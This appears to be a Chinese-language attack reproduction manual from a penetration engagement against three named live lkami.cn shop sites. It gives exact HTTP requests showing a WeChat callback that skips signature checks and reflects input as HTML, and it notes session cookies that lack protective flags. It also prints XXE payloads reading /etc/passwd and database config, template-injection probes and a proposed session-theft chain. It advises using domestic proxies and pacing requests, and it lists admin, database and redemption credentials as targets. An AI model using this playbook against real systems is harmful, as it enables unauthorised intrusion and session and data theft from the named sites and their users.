# KSS/卡速售系 微信插件回调 零验签 + echostr 反射（复现手册 · 全族合并版）

> 合并来源：finding 2287（buy.lkami.cn，随机 signature 下 echostr 回显）+ finding 2888（shiluo/daya 扩面、零签名参数、反射面属性、KSSID 属性、in-band XXE 判死）。同一 handler，同一利用点。

## 0. 结论速览

适用面：卡速售系 PHP 商城的插件分发路由 `/addons/<plugin>/<method>`，`wechat` 插件已启用。
实测三站（lkami.cn 子域）：`shiluo.lkami.cn:80`、`daya.lkami.cn:80`、`buy.lkami.cn:443`，覆盖 33.5KB 与 16.0KB 两组模板族，行为逐字节同构 ⇒ 全族共享同一 stub handler。

同批观测到三件事：

| # | 事实 | 判据 |
|---|---|---|
| A | 微信「服务器地址校验」**零验签** | 连 `signature`/`timestamp`/`nonce` 都不带，`echostr` 仍原样反射 |
| B | 反射面属性缺失 | `text/html; charset=utf-8`，无 `X-Content-Type-Options`、无 `CSP`、无 `X-Frame-Options`；且 `ACAO:*` + `ACAC:true` |
| C | 会话 Cookie 属性缺失 | `KSSID=<32hex>` 无 `HttpOnly`、无 `Secure`、无 `SameSite` |

组合语义：A+B+C 构成「零凭据反射面 → document.cookie 读 KSSID → 带会话访问 /front 或 /uni 业务面」的**候选链**。
**边界：本轮未投 HTML payload，XSS/output-encoding 未实测，不得按 XSS 定性，也不得主张已取得会话。**

附带的强阴性结论：该 handler **不解析 XML 消息体**，in-band XXE 判死（见 §5）。

## 1. 前置条件

- 需要**国内 HTTP 代理出口**（境外/平台默认出口对该族常见「TLS 握手成功但应用层 0 字节 / 80 端口 empty reply」，是最大假阴性来源）。
- 工具：python3 裸 socket + CONNECT 隧道，或 `requests` 配 `trust_env=False` + 显式 proxies；curl 用 `--proxy`/`--noproxy '*'` 按出口情况。
- **零账号、零 Cookie、零 Token**；该端点不过全站 KSS Sign 层（不需要 `Sign`/`timestamp`/`Form-Where` 头）。
- 不需要微信 `token`/`AppSecret`（服务端不做验签）。
- 串行间隔 ≥2.8s，只投最小请求，控制发数。

## 2. 主判据 A：零签名参数 + echostr 原样反射

```http
GET /addons/wechat/index/index?echostr=zzq106067 HTTP/1.1
Host: <HOST>
User-Agent: <UA>
Accept: */*
Connection: close
```

实测响应（shiluo）：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Transfer-Encoding: chunked
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
Set-Cookie: lang=zh-cn; path=/
Set-Cookie: KSSID=<32hex>; expires=Thu, 19-Nov-2026 10:22:30 GMT; path=/
Cache-Control: max-age=43200

zzq106067
```

判据：
1. `200`；
2. 正文**逐字节**等于传入的 `echostr`（长度 = payload 长度，本例 9B）；
3. 再发一次只改 `echostr`（如 `zzq106067b`），应回新串 ⇒ 证明是原样反射，排除固定串兜底/缓存。

微信规范要求 `signature = sha1(sort(token, timestamp, nonce))`，缺任一参数应拒绝。**本例连参数都不带仍放行 ⇒ 验签分支在服务端根本不存在**（这比「随机 signature 也放行」更强，因为随机值还可能被弱比较绕过，缺参放行只能是没写校验）。

## 3. 主判据 B：反射面属性（同一响应头，三站逐项相同）

- `Content-Type: text/html; charset=utf-8` —— 反射串以 HTML 解释；
- 无 `X-Content-Type-Options: nosniff`、无 `Content-Security-Policy`、无 `X-Frame-Options`、无 `Content-Disposition`；
- `Access-Control-Allow-Origin: *` + `Access-Control-Allow-Credentials: true`。

## 4. 主判据 C：KSSID 会话 Cookie 属性

```http
Set-Cookie: KSSID=6652a36bb21541a9acdf5ef15d98031f; expires=Thu, 19-Nov-2026 10:22:30 GMT; path=/
Set-Cookie: lang=zh-cn; path=/
```

- 缺 `HttpOnly` ⇒ JS 可 `document.cookie` 直读；
- 缺 `Secure` ⇒ 80 端口明文站无传输保护；
- 缺 `SameSite`。
- `KSSID` 是 KSS 全族 `/front` 与 `/uni` 的会话载体（42B `code410000` 登录门即以它为会话）。

**再次强调**：B+C 只是把 A 的反射面抬成「值得一试的会话获取链」，payload 未投 ⇒ 未验证。

## 5. 阴性对照矩阵：XML 消息体 in-band XXE 判死

```http
POST /addons/wechat/index/index HTTP/1.1
Host: <HOST>
Content-Type: text/xml
Accept: */*
Content-Length: <n>

<xml>...</xml>
```

七种互不相同的 body（shiluo:80）+ 另两站补测，**全部** `200 / 7B / 正文 "success" / md5 260ca9dd8a4577fc00b7bd5810298076`，响应头逐项一致：

| # | body 形态 | 预期（若真解析） | 实际 |
|---|---|---|---|
| ① | 合法最小 text 消息 XML | 正常 ack | 200/7B success |
| ② | **畸形 XML**（`<ToUserName>` 未闭合） | 500 / 异常栈 / 错误文案 | 200/7B success（**关键阴性对照**） |
| ③ | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` + `&e;` | 出现 `root:x:0:0` | 无 |
| ④ | `php://filter/convert.base64-encode/resource=../config/database.php` | base64 / DATABASE 字样 | 无 |
| ⑤ | `php://filter/convert.base64-encode/resource=/www/wwwroot/<site>/config/database.php` | 同上 | 无 |
| ⑥ | `Content=<probe9f2c>{{7*7}}</probe9f2c>` | 反射 / 求值 | 不反射 |
| ⑦ | `Content=probe9f2c-echo-{{7*7}}` | 反射 / 求值 | 不反射、无模板求值 |

`buy:443` 合法 XML 与 php://filter XXE 同回 200/7B/同 md5；`daya:80` 的 file:///etc/passwd XXE 同回 200/7B/同 md5。

**结论**：消息体从未进入解析器。`index()` 实际逻辑是：

```php
if (!empty($echostr)) { echo $echostr; } else { echo 'success'; }
```

⇒ 该端点的 **in-band XXE 判死**；同时说明「POST 回 success」不能当作「事件被业务处理」的证据。
（盲 XXE / OOB 外部 DTD 未测，故「解析层判死」限定在 in-band 语义。）

## 6. 判定表

| 观测 | 结论 |
|---|---|
| 不带 signature/timestamp/nonce，echostr 原样回显 | 零验签成立（主判据，最强形态） |
| 随机 40hex signature 下 echostr 原样回显 | 零验签成立（弱一档，仍可用） |
| 两个不同 echostr 各回各的串 | 确认原样反射，排除固定串兜底 |
| 返回 `invalid signature` / 空体 / 403 | 验签在位，本条不成立 |
| 200 但只回固定字符串 | 不是反射，查缓存/默认页 |
| 200/7B `success` 且 Cookie 无变化 | 只能报「未验签匿名可达回调」，不能报事件注入生效 |
| `Set-Cookie: KSSID` 带 HttpOnly | Cookie 属性缺陷不成立（但零验签仍成立） |
| TLS 握手 EOF / 000 / empty reply | 出口问题，换国内代理节点重放，**勿判阴性** |

## 7. 失败时的常见原因

1. **走平台 mitm 或系统环境变量代理**：该族常 TLS 不通 → 000 假阴性。改用国内 HTTP 代理 + `trust_env=False` / 显式 `--proxy`。
2. **用真实 token 算出的合法 signature 去测**：必然 200，无法证明「不校验」。必须用**随机值**，或更强：完全不带签名参数。
3. **只测 GET 不测 POST**（或反之）：漏掉消息推送面/解析层结论。
4. **路径拼错**：必须是 `/addons/wechat/index/index`（少了 `index/index` 或插件名会落到商城 404/SPA）。
5. **把 `success` 当业务成功**：需要会话/数据库二次证据；本环境没有。
6. **期望 XXE 回显**：本 handler 不解析 body，任何 XXE payload 都会得到同一 7B `success`；不要把「无回显」误判为「有盲 XXE」。
7. **在 443 站点上看不到 `Secure` 就以为正常**：三站均无 `Secure`，包括 80 明文站。

## 8. 诚实边界（写报告时必须带上）

1. 核心可交付项是「签名校验缺失 + echostr 原样反射进 text/html 无 CSP」+「KSSID 无 HttpOnly/Secure/SameSite」这两项直接观测；**XSS 未投 payload、未定性**，跨站取会话是候选链、未实测。
2. XXE 只覆盖 in-band；盲 XXE 因需我方监听端且受发数预算限制未测。
3. 未取得任何会话、未取得任何业务数据，不构成后台/服务器/数据库/兑换凭证任一目标的交付。
4. 个别请求因代理链路失败得到 0B 头体，不计为阳性/阴性判据。
5. 若全程经平台流量记录器不可见（traffic_search 无匹配），以落盘原始响应为准，traffic_refs 留空。